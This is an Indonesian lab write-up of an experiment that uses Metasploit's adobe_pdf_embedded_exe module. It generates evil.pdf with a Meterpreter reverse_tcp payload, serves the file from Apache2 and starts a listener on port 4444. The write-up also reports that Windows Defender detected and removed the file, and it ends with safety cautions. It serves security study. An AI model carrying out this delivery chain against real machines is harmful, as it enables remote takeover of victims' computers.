# Metasploit PDF Exploit Lab

Dokumentasi eksperimen keamanan file PDF menggunakan Metasploit Framework di Kali Linux.

**Author:** Muhammad Ariq Mubarak
**Platform:** Kali Linux
**Framework:** Metasploit Framework v6.5.3-dev
**Target:** Windows
**Web Server:** Apache2
**Module:** `exploit/windows/fileformat/adobe_pdf_embedded_exe`

---

## 1. Menjalankan Metasploit Framework

Buka terminal Kali Linux dan jalankan:

```bash
sudo msfconsole
```

Metasploit berhasil dijalankan dengan informasi versi:

```text
metasploit v6.5.3-dev
```

## 2. Mengidentifikasi Modul PDF

Cari modul yang berkaitan dengan Adobe PDF:

```text
msf > search adobe_pdf
```

Periksa informasi modul:

```text
msf > info exploit/windows/fileformat/adobe_pdf_embedded_exe
```

Modul yang dipelajari:

```text
exploit/windows/fileformat/adobe_pdf_embedded_exe
```

Modul ini berkaitan dengan demonstrasi keamanan pemrosesan file PDF pada Adobe Reader versi tertentu.

## 3. Memeriksa Konfigurasi Modul

Pilih modul:

```text
msf > use exploit/windows/fileformat/adobe_pdf_embedded_exe
```

Tampilkan konfigurasi:

```text
msf > show options
```

Parameter yang ditampilkan:

| Parameter    | Keterangan           |
| ------------ | -------------------- |
| `FILENAME`   | Nama file keluaran   |
| `INFILENAME` | File PDF template    |
| `LHOST`      | Alamat listener      |
| `LPORT`      | Port komunikasi      |
| `PAYLOAD`    | Payload yang dipilih |

Payload yang digunakan dalam eksperimen:

```text
windows/x64/meterpreter/reverse_tcp
```

Target yang ditampilkan modul:

```text
Adobe Reader v8.x, v9.x /
Windows XP SP3, Vista, 7, dan 10
```

## 4. Identifikasi Alamat IP Kali Linux

Periksa konfigurasi jaringan:

```bash
ip addr
```

Alternatif tampilan singkat:

```bash
ip -br addr
```

Hasil pemeriksaan menunjukkan interface:

```text
eth0
192.168.xxx.xxx/24
```

Alamat IP disamarkan untuk dokumentasi publik.

## 5. Hasil Pembuatan File PDF

Dalam eksperimen, modul berhasil memproses template PDF dan menghasilkan file pengujian.

Output Metasploit:

```text
[*] Reading template.pdf...
[*] Parsing template.pdf...
[*] Using configured payload...
[+] Parsing Successful.
[+] File created successfully.
```

Nama file:

```text
evil.pdf
```

Lokasi keluaran:

```text
/root/.msf4/local/evil.pdf
```

## 6. Menyiapkan Apache2 Web Server

Setelah file PDF dibuat, dilakukan persiapan web server Apache2.

### Memindahkan File PDF

Pada eksperimen, file dipindahkan ke direktori document root Apache2:

```bash
sudo mv /root/.msf4/local/evil.pdf /var/www/html/evil.pdf
```

### Menjalankan Apache2

```bash
sudo systemctl start apache2.service
```

### Memeriksa Status Apache2

```bash
sudo systemctl status apache2.service
```

Hasil pemeriksaan:

```text
● apache2.service - The Apache HTTP Server
     Loaded: loaded
     Active: active (running)
```

\<badge color="success">Berhasil\</badge> Apache2 berhasil berjalan.

## 7. Alamat Akses Web Server

Apache2 menggunakan direktori `/var/www/html/` sebagai document root pada konfigurasi ini.

Secara umum, file di dalam direktori tersebut memiliki pola alamat:

```text
http://ALAMAT-IP-KALI/NAMA-FILE
```

Contoh format URL untuk dokumentasi:

```text
http://192.168.xxx.xxx/evil.pdf
```

Keterangan:

| Bagian            | Fungsi                     |
| ----------------- | -------------------------- |
| `http://`         | Protokol HTTP              |
| `192.168.xxx.xxx` | Alamat IP Kali Linux       |
| `/evil.pdf`       | Nama file PDF yang diminta |

**Catatan:** URL di atas merupakan format alamat berdasarkan eksperimen, bukan alamat publik yang dapat diakses dari luar jaringan lokal. Jangan gunakan URL tersebut untuk mendistribusikan file yang terdeteksi berbahaya.

## 8. Pemeriksaan Reverse TCP Handler

Eksperimen juga mempelajari modul handler:

```text
msf > info exploit/multi/handler
```

Payload yang terlihat pada konfigurasi:

```text
windows/x64/meterpreter/reverse_tcp
```

Informasi listener:

| Parameter | Nilai             |
| --------- | ----------------- |
| LHOST     | `192.168.xxx.xxx` |
| LPORT     | `4444`            |
| Protocol  | TCP               |
| Handler   | Reverse TCP       |

Lalu ketik exploit

Output ketika listener mulai berjalan:

```text
[*] Started reverse TCP handler on
192.168.xxx.xxx:4444
```

Status tersebut menunjukkan listener berhasil dimulai. Namun, belum membuktikan bahwa koneksi dari target berhasil terbentuk.

## 9. Pengujian dan Deteksi Windows Defender

File pengujian sempat diperiksa pada komputer Windows utama.

Windows Security menampilkan dua deteksi:

| Deteksi                     | Kategori |
| --------------------------- | -------- |
| `Trojan:Win32/Zusy.NCD!MTB` | Severe   |
| `Trojan:JS/Pdfjsc.CS!eml`   | Severe   |

Windows Defender berhasil mengidentifikasi file sebagai ancaman.

File pengujian tidak boleh dipulihkan atau dijalankan kembali. Jadi file langsung dihapus sama Windows Defender soalnya terdeteksi Torjan

## 10. Hasil Eksperimen

| Aktivitas                             | Hasil               |
| ------------------------------------- | ------------------- |
| Menjalankan Metasploit                | Berhasil            |
| Mengidentifikasi modul PDF            | Berhasil            |
| Memeriksa konfigurasi modul           | Berhasil            |
| Mengidentifikasi IP Kali Linux        | Berhasil            |
| Memproses template PDF                | Berhasil            |
| Membuat file pengujian                | Berhasil            |
| Memindahkan file ke direktori Apache2 | Berhasil            |
| Menjalankan Apache2                   | Berhasil            |
| Menjalankan reverse TCP listener      | Berhasil            |
| Deteksi Windows Defender              | Terdeteksi          |
| Meterpreter Session                   | Belum terkonfirmasi |

## 11. Kesimpulan

Eksperimen ini memberikan pemahaman mengenai penggunaan Metasploit Framework, pengenalan modul keamanan file PDF, konfigurasi payload, serta konsep komunikasi reverse TCP.

Selain itu, eksperimen memperlihatkan proses persiapan Apache2 sebagai web server dan cara kerja document root dalam menyajikan file melalui HTTP.

Keberhasilan pembuatan file, berjalannya web server, dan aktifnya listener merupakan tahapan yang berbeda. Ketiganya tidak otomatis membuktikan bahwa target berhasil menjalankan payload atau membentuk Meterpreter Session.

Windows Defender berhasil mendeteksi ancaman pada file pengujian.

## 12. Catatan Keamanan

- Lakukan eksperimen hanya pada lingkungan virtual yang terisolasi dan berada dalam kendali sendiri.
- Jangan menjalankan file pengujian pada komputer utama.
- Jangan menonaktifkan Windows Defender untuk melewati deteksi.
- Jangan mengunggah file `evil.pdf` atau payload ke repository publik.
- Gunakan file PDF biasa untuk demonstrasi akses Apache2.
- Gunakan artefak yang aman dan sudah dibersihkan untuk dokumentasi publik.

---

**Muhammad Ariq Mubarak**
